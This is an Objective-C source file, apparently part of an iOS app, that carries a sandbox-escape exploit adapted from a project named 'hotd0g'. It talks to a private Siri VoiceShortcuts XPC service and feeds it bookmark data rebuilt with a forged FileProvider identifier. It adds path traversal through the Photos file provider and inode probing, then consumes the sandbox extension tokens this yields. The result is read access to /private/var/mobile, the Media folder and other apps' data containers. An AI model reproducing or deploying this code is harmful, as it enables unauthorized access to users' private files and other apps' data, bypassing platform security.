//
//  WQHotd0gBridge.m
//  M7C10
//
//  Adapted from lostfnm/hotd0g (https://github.com/lostfnm/hotd0g),
//  with byte-exact bookmark serialization (BMRead32/BMEmit/RebuildWithKey),
//  negative caching, and non-blocking UI status.
//
//  GPL-3.0-or-later.
//

#import "WQHotd0gBridge.h"
#import "WQAccess.h"

#import <TargetConditionals.h>
#import <dirent.h>
#import <dlfcn.h>
#import <errno.h>
#import <fcntl.h>
#import <stdatomic.h>
#import <stdlib.h>
#import <string.h>
#import <sys/stat.h>
#import <sys/xattr.h>
#import <unistd.h>

extern int64_t sandbox_extension_consume(const char *token);

@interface NSXPCConnection (WQHotd0g)
- (instancetype)initWithMachServiceName:(NSString *)name options:(NSUInteger)options;
- (void)setRemoteObjectInterface:(id)remoteInterface;
- (void)setInterruptionHandler:(void (^)(void))handler;
- (void)setInvalidationHandler:(void (^)(void))handler;
- (void)resume;
- (id)remoteObjectProxyWithErrorHandler:(void (^)(NSError *error))handler;
@end

@interface NSXPCInterface (WQHotd0g)
+ (id)interfaceWithProtocol:(Protocol *)protocol;
@end

@protocol WQHotd0gVoiceShortcuts <NSObject>
- (void)getVoiceShortcutsWithCompletion:(void (^)(NSArray *shortcuts, NSError *error))completion;
- (void)resolveBookmarkData:(NSData *)data
                 completion:(void (^)(id wrapper, NSData *bookmark, NSError *error))completion;
@end

static NSString *wq_hd_norm(NSString *path)
{
    NSString *std = path.stringByStandardizingPath ?: @"";
    if ([std isEqualToString:@"/var"] || [std hasPrefix:@"/var/"]) {
        return [@"/private" stringByAppendingString:std];
    }
    return std;
}

static atomic_int gHDAtomicStatus = 0; // 0 = unknown, 1 = available, -1 = unavailable

#if TARGET_OS_IPHONE && !TARGET_OS_SIMULATOR

static NSLock *gHDLock = nil;
static id gHDConn = nil;
static id<WQHotd0gVoiceShortcuts> gHDProxy = nil;
static NSMutableSet<NSString *> *gHDGrantedPaths = nil;
static NSMutableSet<NSString *> *gHDFailedPaths = nil;
static NSMutableDictionary<NSString *, NSNumber *> *gHDKnownInodes = nil;
static NSData *gHDCarrierBM = nil;
static NSString *gHDCarrierBlob = nil;
static BOOL gHDTriedRootScan = NO;

static void wq_hd_init_state(void)
{
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        gHDLock = [NSLock new];
        gHDGrantedPaths = [NSMutableSet new];
        gHDFailedPaths = [NSMutableSet new];
        gHDKnownInodes = [NSMutableDictionary new];
    });
}

static BOOL wq_hd_is_supported_path(NSString *canonical)
{
    return [canonical isEqualToString:@"/private/var/mobile"]
        || [canonical isEqualToString:@"/private/var/mobile/Containers"]
        || [canonical hasPrefix:@"/private/var/mobile/Containers/"]
        || [canonical isEqualToString:@"/private/var/mobile/Media"]
        || [canonical hasPrefix:@"/private/var/mobile/Media/"]
        || [canonical isEqualToString:@"/private/var/mobile/Library"]
        || [canonical hasPrefix:@"/private/var/mobile/Library/"];
}

static void wq_hd_load_frameworks(void)
{
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        const char *paths[] = {
            "/System/Library/PrivateFrameworks/VoiceShortcuts.framework/VoiceShortcuts",
            "/System/Library/PrivateFrameworks/LinkServices.framework/LinkServices",
            "/System/Library/PrivateFrameworks/LinkMetadata.framework/LinkMetadata",
            "/System/Library/PrivateFrameworks/WorkflowKit.framework/WorkflowKit",
            "/System/Library/Frameworks/FileProvider.framework/FileProvider",
        };
        for (size_t i = 0; i < sizeof(paths) / sizeof(paths[0]); i++) {
            (void)dlopen(paths[i], RTLD_NOW);
        }
    });
}

static BOOL wq_hd_connect(void)
{
    wq_hd_init_state();
    [gHDLock lock];
    if (gHDProxy && gHDConn) {
        [gHDLock unlock];
        return YES;
    }

    wq_hd_load_frameworks();
    Class connCls = NSClassFromString(@"NSXPCConnection");
    Class ifaceCls = NSClassFromString(@"NSXPCInterface");
    if (!connCls || !ifaceCls) {
        [gHDLock unlock];
        return NO;
    }

    id conn = [[connCls alloc] initWithMachServiceName:@"com.apple.siri.VoiceShortcuts.xpc" options:0];
    if (!conn) {
        [gHDLock unlock];
        return NO;
    }

    Protocol *realProto = NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface");
    id iface = [ifaceCls interfaceWithProtocol:realProto ?: @protocol(WQHotd0gVoiceShortcuts)];
    [conn setRemoteObjectInterface:iface];
    [conn setInterruptionHandler:^{}];
    [conn setInvalidationHandler:^{
        [gHDLock lock];
        gHDProxy = nil;
        gHDConn = nil;
        [gHDLock unlock];
    }];
    [conn resume];

    id<WQHotd0gVoiceShortcuts> proxy = [conn remoteObjectProxyWithErrorHandler:^(NSError * __unused err) {}];
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    __block BOOL replied = NO;
    [proxy getVoiceShortcutsWithCompletion:^(NSArray * __unused shortcuts, NSError * __unused error) {
        replied = YES;
        dispatch_semaphore_signal(sem);
    }];
    if (dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, (int64_t)(3000 * NSEC_PER_MSEC))) != 0 || !replied) {
        wq_log(@"hotd0g: VoiceShortcuts XPC did not reply within 3s");
        gHDConn = nil;
        gHDProxy = nil;
        [gHDLock unlock];
        return NO;
    }

    gHDConn = conn;
    gHDProxy = proxy;
    [gHDLock unlock];
    return YES;
}

static BOOL wq_hd_resolve_bookmark(NSData *bm, NSString **outURL, NSData **outScope, NSTimeInterval timeout)
{
    if (!bm.length) return NO;
    if (!wq_hd_connect()) return NO;

    id<WQHotd0gVoiceShortcuts> proxy = nil;
    [gHDLock lock];
    proxy = gHDProxy;
    [gHDLock unlock];
    if (!proxy) return NO;

    __block NSString *resolved = nil;
    __block NSData *scope = nil;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [proxy resolveBookmarkData:bm completion:^(id wrapper, NSData * __unused replyBM, NSError * __unused error) {
        if (wrapper) {
            @try {
                scope = [wrapper valueForKey:@"scope"];
                resolved = [[wrapper valueForKey:@"url"] path];
            } @catch (NSException * __unused ex) {}
        }
        dispatch_semaphore_signal(sem);
    }];
    if (dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, (int64_t)(timeout * NSEC_PER_SEC))) != 0) {
        return NO;
    }
    if (outURL) *outURL = resolved;
    if (outScope) *outScope = scope;
    return scope.length > 0;
}

static int64_t wq_hd_consume_scope(NSData *scope)
{
    if (!scope.length) return -1;
    NSMutableData *nul = [scope mutableCopy];
    char z = 0;
    [nul appendBytes:&z length:1];
    return sandbox_extension_consume((const char *)nul.bytes);
}

#pragma mark - Exact Bookmark Blob Serializer (from hotd0g Hotd0gShim.m)

static uint32_t wq_bm_read32(NSData *d, NSUInteger off, BOOL *ok)
{
    if (off + 4 > d.length) { *ok = NO; return 0; }
    uint32_t v = 0;
    [d getBytes:&v range:NSMakeRange(off, 4)];
    return OSSwapLittleToHostInt32(v);
}

static uint32_t wq_bm_key_offset(NSData *bm, NSUInteger hdr, uint32_t key)
{
    BOOL ok = YES;
    uint32_t tocOff = wq_bm_read32(bm, hdr, &ok);
    int guard = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = hdr + tocOff;
        uint32_t next  = wq_bm_read32(bm, t + 12, &ok);
        uint32_t count = wq_bm_read32(bm, t + 16, &ok);
        if (!ok || count > 256) break;
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t k = wq_bm_read32(bm, e, &ok);
            uint32_t o = wq_bm_read32(bm, e + 4, &ok);
            if (!ok) break;
            if (k == key) return o;
        }
        tocOff = next;
    }
    return UINT32_MAX;
}

static uint32_t wq_bm_append(NSMutableData *body, uint32_t type, const void *data, uint32_t len)
{
    while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
    uint32_t off = (uint32_t)body.length;
    uint32_t l = OSSwapHostToLittleInt32(len);
    uint32_t t = OSSwapHostToLittleInt32(type);
    [body appendBytes:&l length:4];
    [body appendBytes:&t length:4];
    if (len) [body appendBytes:data length:len];
    while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
    return off;
}

static uint32_t wq_bm_emit(NSData *src, NSUInteger hdr, uint32_t oldOff,
                           NSMutableData *body, NSMutableDictionary *memo,
                           uint32_t leafOldOff, NSData *leafReplacement,
                           uint32_t leafType, BOOL *bad)
{
    if (*bad) return 0;
    if (oldOff == leafOldOff && leafReplacement) {
        return wq_bm_append(body, leafType, leafReplacement.bytes, (uint32_t)leafReplacement.length);
    }
    NSNumber *seen = memo[@(oldOff)];
    if (seen) return seen.unsignedIntValue;

    BOOL ok = YES;
    NSUInteger base = hdr + oldOff;
    uint32_t len  = wq_bm_read32(src, base, &ok);
    uint32_t type = wq_bm_read32(src, base + 4, &ok);
    if (!ok || base + 8 + len > src.length) { *bad = YES; return 0; }

    uint32_t newOff;
    if (type == 0x0601) {
        NSMutableArray *children = [NSMutableArray array];
        for (uint32_t i = 0; i + 4 <= len; i += 4) {
            uint32_t c = wq_bm_read32(src, base + 8 + i, &ok);
            if (!ok) { *bad = YES; return 0; }
            [children addObject:@(wq_bm_emit(src, hdr, c, body, memo, leafOldOff, leafReplacement, leafType, bad))];
            if (*bad) return 0;
        }
        NSMutableData *offs = [NSMutableData data];
        for (NSNumber *n in children) {
            uint32_t v = OSSwapHostToLittleInt32(n.unsignedIntValue);
            [offs appendBytes:&v length:4];
        }
        newOff = wq_bm_append(body, 0x0601, offs.bytes, (uint32_t)offs.length);
    } else {
        newOff = wq_bm_append(body, type, (const uint8_t *)src.bytes + base + 8, len);
    }
    memo[@(oldOff)] = @(newOff);
    return newOff;
}

static NSData *_Nullable wq_bm_record_for(NSData *bm, uint32_t key)
{
    BOOL ok = YES;
    uint32_t hdr = wq_bm_read32(bm, 12, &ok);
    if (!ok) return nil;
    uint32_t off = wq_bm_key_offset(bm, hdr, key);
    if (off == UINT32_MAX) return nil;
    NSUInteger base = hdr + off;
    uint32_t len  = wq_bm_read32(bm, base, &ok);
    if (!ok || base + 8 + len > bm.length) return nil;
    return [bm subdataWithRange:NSMakeRange(base + 8, len)];
}

static NSData *_Nullable wq_bm_rebuild_with_key(NSData *src, uint32_t key, NSData *newRec, uint32_t newType)
{
    BOOL ok = YES;
    uint32_t hdr = wq_bm_read32(src, 12, &ok);
    if (!ok || hdr < 16 || hdr > src.length) return nil;
    uint32_t targetOff = wq_bm_key_offset(src, hdr, key);

    NSMutableArray *tocIDs = [NSMutableArray array];
    NSMutableArray *tocEntries = [NSMutableArray array];
    uint32_t tocOff = wq_bm_read32(src, hdr, &ok);
    int guard = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = hdr + tocOff;
        uint32_t tid = wq_bm_read32(src, t + 8, &ok);
        uint32_t next = wq_bm_read32(src, t + 12, &ok);
        uint32_t count = wq_bm_read32(src, t + 16, &ok);
        if (!ok || count > 256) return nil;
        NSMutableArray *ents = [NSMutableArray array];
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t k = wq_bm_read32(src, e, &ok);
            uint32_t o = wq_bm_read32(src, e + 4, &ok);
            if (!ok) return nil;
            [ents addObject:@[@(k), @(o)]];
        }
        [tocIDs addObject:@(tid)];
        [tocEntries addObject:ents];
        tocOff = next;
    }
    if (!tocIDs.count) return nil;
    if (targetOff == UINT32_MAX && newRec) {
        NSMutableArray *primary = tocEntries[0];
        if (primary.count >= 256) return nil;
        [primary addObject:@[@(key), @(UINT32_MAX)]];
    }

    NSMutableData *body = [NSMutableData data];
    uint32_t zero = 0;
    [body appendBytes:&zero length:4];
    NSMutableDictionary *memo = [NSMutableDictionary dictionary];
    BOOL bad = NO;
    NSMutableArray *newEntries = [NSMutableArray array];
    for (NSArray *ents in tocEntries) {
        NSMutableArray *ne = [NSMutableArray array];
        for (NSArray *kv in ents) {
            uint32_t k = [kv[0] unsignedIntValue];
            uint32_t o = [kv[1] unsignedIntValue];
            uint32_t n = wq_bm_emit(src, hdr, o, body, memo,
                                    newRec ? targetOff : UINT32_MAX, newRec, newType, &bad);
            if (bad) return nil;
            [ne addObject:@[@(k), @(n)]];
        }
        [newEntries addObject:ne];
    }

    NSMutableArray *tocOffsets = [NSMutableArray array];
    for (NSUInteger i = 0; i < newEntries.count; i++) {
        while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
        [tocOffsets addObject:@(body.length)];
        NSArray *ne = newEntries[i];
        uint32_t count = (uint32_t)ne.count;
        uint32_t size = 20 + count * 12 - 8;
        uint32_t magic = 0xfffffffeU;
        uint32_t tid = [tocIDs[i] unsignedIntValue];
        uint32_t next = 0;
        uint32_t v;
        v = OSSwapHostToLittleInt32(size);  [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(magic); [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(tid);   [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(next);  [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(count); [body appendBytes:&v length:4];
        for (NSArray *kv in ne) {
            v = OSSwapHostToLittleInt32([kv[0] unsignedIntValue]); [body appendBytes:&v length:4];
            v = OSSwapHostToLittleInt32([kv[1] unsignedIntValue]); [body appendBytes:&v length:4];
            v = 0; [body appendBytes:&v length:4];
        }
    }
    for (NSUInteger i = 0; i + 1 < tocOffsets.count; i++) {
        uint32_t nextOff = OSSwapHostToLittleInt32([tocOffsets[i + 1] unsignedIntValue]);
        [body replaceBytesInRange:NSMakeRange([tocOffsets[i] unsignedIntValue] + 12, 4)
                        withBytes:&nextOff length:4];
    }
    uint32_t firstTOC = OSSwapHostToLittleInt32([tocOffsets[0] unsignedIntValue]);
    [body replaceBytesInRange:NSMakeRange(0, 4) withBytes:&firstTOC length:4];

    NSMutableData *outBM = [NSMutableData dataWithBytes:src.bytes length:hdr];
    [outBM appendData:body];
    uint32_t total = OSSwapHostToLittleInt32((uint32_t)outBM.length);
    [outBM replaceBytesInRange:NSMakeRange(4, 4) withBytes:&total length:4];
    return outBM;
}

static BOOL wq_hd_extract_carrier(NSString *path, NSData **outBM, NSString **outBlob)
{
    NSData *bm = [[NSURL fileURLWithPath:path] bookmarkDataWithOptions:0
                                        includingResourceValuesForKeys:nil
                                                         relativeToURL:nil
                                                                 error:nil];
    NSData *rec = bm.length ? wq_bm_record_for(bm, 0x2070) : nil;
    NSString *fpid = rec.length ? [[NSString alloc] initWithData:rec encoding:NSUTF8StringEncoding] : nil;
    NSArray<NSString *> *parts = [fpid componentsSeparatedByString:@"/"];
    if (parts.count >= 4 && [parts[1] length] > 0) {
        if (outBM) *outBM = bm;
        if (outBlob) *outBlob = parts[1];
        return YES;
    }
    return NO;
}

static BOOL wq_hd_ensure_carrier(NSData **outBM, NSString **outBlob)
{
    wq_hd_init_state();
    [gHDLock lock];
    if (gHDCarrierBM && gHDCarrierBlob) {
        if (outBM) *outBM = gHDCarrierBM;
        if (outBlob) *outBlob = gHDCarrierBlob;
        [gHDLock unlock];
        return YES;
    }
    [gHDLock unlock];

    NSString *docs = @"/private/var/mobile/Library/Mobile Documents";
    NSURL *docsURL = [NSURL fileURLWithPath:docs];
    NSData *docsBM = [docsURL bookmarkDataWithOptions:0 includingResourceValuesForKeys:nil relativeToURL:nil error:nil];
    if (docsBM.length) {
        NSData *docsScope = nil;
        if (wq_hd_resolve_bookmark(docsBM, NULL, &docsScope, 3.0)) {
            (void)wq_hd_consume_scope(docsScope);
        }
    }

    NSData *bm = nil;
    NSString *blob = nil;
    if (!wq_hd_extract_carrier(@"/private/var/mobile/Library/Mobile Documents/com~apple~CloudDocs", &bm, &blob)) {
        NSArray<NSString *> *entries = [NSFileManager.defaultManager contentsOfDirectoryAtPath:docs error:nil];
        for (NSString *entry in entries) {
            if (wq_hd_extract_carrier([docs stringByAppendingPathComponent:entry], &bm, &blob)) {
                break;
            }
        }
    }
    if (!bm || !blob.length) {
        wq_log(@"hotd0g: failed to acquire FileProvider carrier bookmark in Mobile Documents");
        return NO;
    }

    [gHDLock lock];
    gHDCarrierBM = bm;
    gHDCarrierBlob = blob;
    if (outBM) *outBM = gHDCarrierBM;
    if (outBlob) *outBlob = gHDCarrierBlob;
    [gHDLock unlock];
    return YES;
}

static BOOL wq_hd_probe_provider(NSString *provider, NSString *domain, NSString *item, NSString *_Nullable *outResolved)
{
    NSData *bm = nil;
    NSString *blob = nil;
    if (!wq_hd_ensure_carrier(&bm, &blob)) return NO;

    NSString *fpid = [NSString stringWithFormat:@"fp:/%@/%@/%@/%@", blob, provider, domain ?: @"", item];
    NSData *forged = wq_bm_rebuild_with_key(bm, 0x2070, [fpid dataUsingEncoding:NSUTF8StringEncoding], 0x0101);
    if (!forged.length) return NO;

    NSString *url = nil;
    NSData *scope = nil;
    if (!wq_hd_resolve_bookmark(forged, &url, &scope, 3.0)) {
        return NO;
    }
    if (wq_hd_consume_scope(scope) < 0) return NO;
    if (outResolved) *outResolved = wq_hd_norm(url ?: @"");
    return YES;
}

static BOOL wq_hd_verify_openable(NSString *canonical)
{
    const char *p = canonical.fileSystemRepresentation;
    if (!p) return NO;
    struct stat st = {0};
    if (lstat(p, &st) != 0) return NO;
    if (S_ISDIR(st.st_mode)) {
        DIR *d = opendir(p);
        if (!d) return NO;
        closedir(d);
        return YES;
    }
    int fd = open(p, O_RDONLY | O_CLOEXEC | O_NONBLOCK);
    if (fd < 0) return NO;
    close(fd);
    return YES;
}

static BOOL wq_hd_try_plain_bookmark(NSString *canonical)
{
    NSData *bm = [[NSURL fileURLWithPath:canonical] bookmarkDataWithOptions:0
                                            includingResourceValuesForKeys:nil
                                                             relativeToURL:nil
                                                                     error:nil];
    if (!bm.length) return NO;
    NSData *scope = nil;
    if (!wq_hd_resolve_bookmark(bm, NULL, &scope, 3.0)) return NO;
    if (wq_hd_consume_scope(scope) < 0) return NO;
    return wq_hd_verify_openable(canonical);
}

static BOOL wq_hd_try_photos_route(NSString *canonical)
{
    NSString *mediaRoot = @"/private/var/mobile/Media";
    NSString *containersRoot = @"/private/var/mobile/Containers";
    NSString *item = nil;

    if ([canonical isEqualToString:@"/private/var/mobile"]) {
        item = @"../../../../..";
    } else if ([canonical isEqualToString:mediaRoot]) {
        item = @"../../../../../Media";
    } else if ([canonical hasPrefix:[mediaRoot stringByAppendingString:@"/"]]) {
        item = [@"../../../../../Media" stringByAppendingString:[canonical substringFromIndex:mediaRoot.length]];
    } else if ([canonical isEqualToString:containersRoot]) {
        item = @"../../../..";
    } else if ([canonical hasPrefix:[containersRoot stringByAppendingString:@"/"]]) {
        item = [@"../../../../" stringByAppendingString:[canonical substringFromIndex:containersRoot.length + 1]];
    } else {
        return NO;
    }

    NSString *resolved = nil;
    if (!wq_hd_probe_provider(@"com.apple.mobileslideshow.PhotosFileProvider", @"", item, &resolved)) {
        return NO;
    }
    return wq_hd_verify_openable(canonical);
}

static unsigned long long wq_hd_walk_inode(NSString *canonical)
{
    if (!wq_hd_is_supported_path(canonical)) {
        return 0;
    }

    [gHDLock lock];
    NSNumber *cachedIno = gHDKnownInodes[canonical];
    NSNumber *mobileRootIno = gHDKnownInodes[@"/private/var/mobile"];
    BOOL alreadyTriedRoot = gHDTriedRootScan;
    [gHDLock unlock];
    if (cachedIno.unsignedLongLongValue > 0) {
        return cachedIno.unsignedLongLongValue;
    }

    unsigned long long rootIno = mobileRootIno.unsignedLongLongValue;
    if (!rootIno) {
        struct stat mst = {0};
        if (lstat("/private/var/mobile", &mst) == 0 && mst.st_ino > 0) {
            rootIno = mst.st_ino;
        } else if (!alreadyTriedRoot) {
            [gHDLock lock];
            gHDTriedRootScan = YES;
            [gHDLock unlock];
            for (unsigned long long i = 1; i <= 512; i++) {
                NSString *resolved = nil;
                if (wq_hd_probe_provider(@"com.apple.FileProvider.LocalStorage", @"", [NSString stringWithFormat:@"fid=%llu", i], &resolved)) {
                    if ([resolved isEqualToString:@"/private/var/mobile"]) {
                        rootIno = i;
                        break;
                    }
                }
            }
        }
        if (rootIno > 0) {
            [gHDLock lock];
            gHDKnownInodes[@"/private/var/mobile"] = @(rootIno);
            [gHDLock unlock];
        }
    }
    if (!rootIno) return 0;
    if ([canonical isEqualToString:@"/private/var/mobile"]) return rootIno;

    NSArray<NSString *> *comps = canonical.pathComponents; // "/", "private", "var", "mobile", ...
    if (comps.count < 4) return 0;

    NSString *curPath = @"/private/var/mobile";
    unsigned long long curIno = rootIno;
    for (NSUInteger i = 4; i < comps.count; i++) {
        NSString *want = comps[i];
        NSString *nextPath = [curPath stringByAppendingPathComponent:want];

        [gHDLock lock];
        NSNumber *stepCached = gHDKnownInodes[nextPath];
        [gHDLock unlock];
        if (stepCached.unsignedLongLongValue > 0) {
            curIno = stepCached.unsignedLongLongValue;
            curPath = nextPath;
            continue;
        }

        struct stat childStat = {0};
        if (lstat(nextPath.fileSystemRepresentation, &childStat) == 0 && childStat.st_ino > 0) {
            curIno = childStat.st_ino;
            curPath = nextPath;
            [gHDLock lock];
            gHDKnownInodes[curPath] = @(curIno);
            [gHDLock unlock];
            continue;
        }

        if (!wq_hd_probe_provider(@"com.apple.FileProvider.LocalStorage", @"", [NSString stringWithFormat:@"fid=%llu", curIno], NULL)) {
            return 0;
        }

        DIR *d = opendir(curPath.fileSystemRepresentation);
        if (!d) return 0;
        unsigned long long nextIno = 0;
        struct dirent *e = NULL;
        while ((e = readdir(d)) != NULL) {
            if (strcmp(e->d_name, want.fileSystemRepresentation) == 0) {
                nextIno = e->d_ino;
                break;
            }
        }
        closedir(d);
        if (!nextIno) return 0;

        curIno = nextIno;
        curPath = nextPath;
        [gHDLock lock];
        gHDKnownInodes[curPath] = @(curIno);
        [gHDLock unlock];
    }
    return curIno;
}

static BOOL wq_hd_try_fid_route(NSString *canonical)
{
    if (!wq_hd_is_supported_path(canonical)) {
        return NO;
    }
    unsigned long long ino = 0;
    struct stat st = {0};
    if (lstat(canonical.fileSystemRepresentation, &st) == 0 && st.st_ino > 0) {
        ino = st.st_ino;
    } else {
        ino = wq_hd_walk_inode(canonical);
    }
    if (!ino) return NO;

    NSString *resolved = nil;
    if (!wq_hd_probe_provider(@"com.apple.FileProvider.LocalStorage", @"", [NSString stringWithFormat:@"fid=%llu", ino], &resolved)) {
        return NO;
    }
    return wq_hd_verify_openable(canonical);
}

#endif // TARGET_OS_IPHONE && !TARGET_OS_SIMULATOR

BOOL wq_hotd0g_cached_available(void)
{
    return atomic_load(&gHDAtomicStatus) == 1;
}

BOOL wq_hotd0g_is_available(void)
{
#if TARGET_OS_IPHONE && !TARGET_OS_SIMULATOR
    int cached = atomic_load(&gHDAtomicStatus);
    if (cached != 0) {
        return cached == 1;
    }
    if ([NSThread isMainThread]) {
        return NO;
    }

    wq_hd_init_state();
    BOOL ok = wq_hd_connect() && wq_hd_ensure_carrier(NULL, NULL);
    atomic_store(&gHDAtomicStatus, ok ? 1 : -1);
    wq_log(@"hotd0g: availability probe -> %@", ok ? @"active" : @"unavailable");
    return ok;
#else
    return NO;
#endif
}

BOOL wq_hotd0g_grant_path(NSString *path)
{
#if TARGET_OS_IPHONE && !TARGET_OS_SIMULATOR
    NSString *canonical = wq_hd_norm(path);
    if (!canonical.length || !wq_hd_is_supported_path(canonical)) {
        return NO;
    }

    struct stat st = {0};
    if (lstat(canonical.fileSystemRepresentation, &st) != 0 && errno == ENOENT) {
        NSString *parent = canonical.stringByDeletingLastPathComponent;
        if (parent.length > 1 && access(parent.fileSystemRepresentation, R_OK | X_OK) == 0) {
            return NO;
        }
    }

    if (wq_hd_verify_openable(canonical)) {
        return YES;
    }

    if ([NSThread isMainThread] && atomic_load(&gHDAtomicStatus) != 1) {
        return NO;
    }

    wq_hd_init_state();
    [gHDLock lock];
    BOOL alreadyGranted = [gHDGrantedPaths containsObject:canonical];
    BOOL knownFailed = [gHDFailedPaths containsObject:canonical];
    [gHDLock unlock];
    if (knownFailed) {
        return NO;
    }
    if (alreadyGranted && wq_hd_verify_openable(canonical)) {
        return YES;
    }

    if (atomic_load(&gHDAtomicStatus) == -1) {
        return NO;
    }

    if (wq_hd_try_photos_route(canonical)
        || wq_hd_try_fid_route(canonical)
        || wq_hd_try_plain_bookmark(canonical)) {
        atomic_store(&gHDAtomicStatus, 1);
        [gHDLock lock];
        if (gHDGrantedPaths.count >= 1024) [gHDGrantedPaths removeAllObjects];
        [gHDGrantedPaths addObject:canonical];
        [gHDLock unlock];
        return YES;
    }

    [gHDLock lock];
    if (gHDFailedPaths.count >= 2048) [gHDFailedPaths removeAllObjects];
    [gHDFailedPaths addObject:canonical];
    [gHDLock unlock];
    return NO;
#else
    (void)path;
    return NO;
#endif
}

NSArray<NSString *> *_Nullable wq_hotd0g_enumerate_dir(NSString *basePath)
{
#if TARGET_OS_IPHONE && !TARGET_OS_SIMULATOR
    NSString *canonical = wq_hd_norm(basePath);
    if (!wq_hd_is_supported_path(canonical)) return nil;
    if (!wq_hotd0g_grant_path(canonical)) return nil;

    DIR *d = opendir(canonical.fileSystemRepresentation);
    if (!d) return nil;

    NSMutableArray<NSString *> *paths = [NSMutableArray array];
    struct dirent *e = NULL;
    while ((e = readdir(d)) != NULL) {
        if (strcmp(e->d_name, ".") == 0 || strcmp(e->d_name, "..") == 0) continue;
        NSString *name = [NSString stringWithUTF8String:e->d_name];
        if (!name.length) continue;
        NSString *full = [canonical stringByAppendingPathComponent:name];
        [paths addObject:full];
    }
    closedir(d);

    [paths sortUsingSelector:@selector(localizedStandardCompare:)];
    return paths.count ? paths : nil;
#else
    (void)basePath;
    return nil;
#endif
}

NSString *_Nullable wq_hotd0g_app_data_container(NSString *bundleID)
{
#if TARGET_OS_IPHONE && !TARGET_OS_SIMULATOR
    if (!bundleID.length) return nil;
    NSArray<NSString *> *apps = wq_hotd0g_enumerate_dir(@"/private/var/mobile/Containers/Data/Application");
    for (NSString *dir in apps) {
        char buf[2048];
        ssize_t xn = getxattr(dir.fileSystemRepresentation, "com.apple.containermanager.identity", buf, sizeof(buf) - 1, 0, 0);
        if (xn > 0) {
            buf[xn] = '\0';
            NSString *raw = [NSString stringWithUTF8String:buf];
            NSString *prefix = [NSString stringWithFormat:@"identifier: %@", bundleID];
            if ([raw containsString:prefix]) {
                (void)wq_hotd0g_grant_path(dir);
                return dir;
            }
        }
        NSString *meta = [dir stringByAppendingPathComponent:@".com.apple.mobile_container_manager.metadata.plist"];
        if (wq_hotd0g_grant_path(dir) && access(meta.fileSystemRepresentation, R_OK) == 0) {
            NSData *data = [NSData dataWithContentsOfFile:meta];
            NSDictionary *plist = data ? [NSPropertyListSerialization propertyListWithData:data options:0 format:nil error:nil] : nil;
            NSString *ident = [plist isKindOfClass:NSDictionary.class] ? plist[@"MCMMetadataIdentifier"] : nil;
            if ([ident isKindOfClass:NSString.class] && [ident isEqualToString:bundleID]) {
                return dir;
            }
        }
    }
    return nil;
#else
    (void)bundleID;
    return nil;
#endif
}
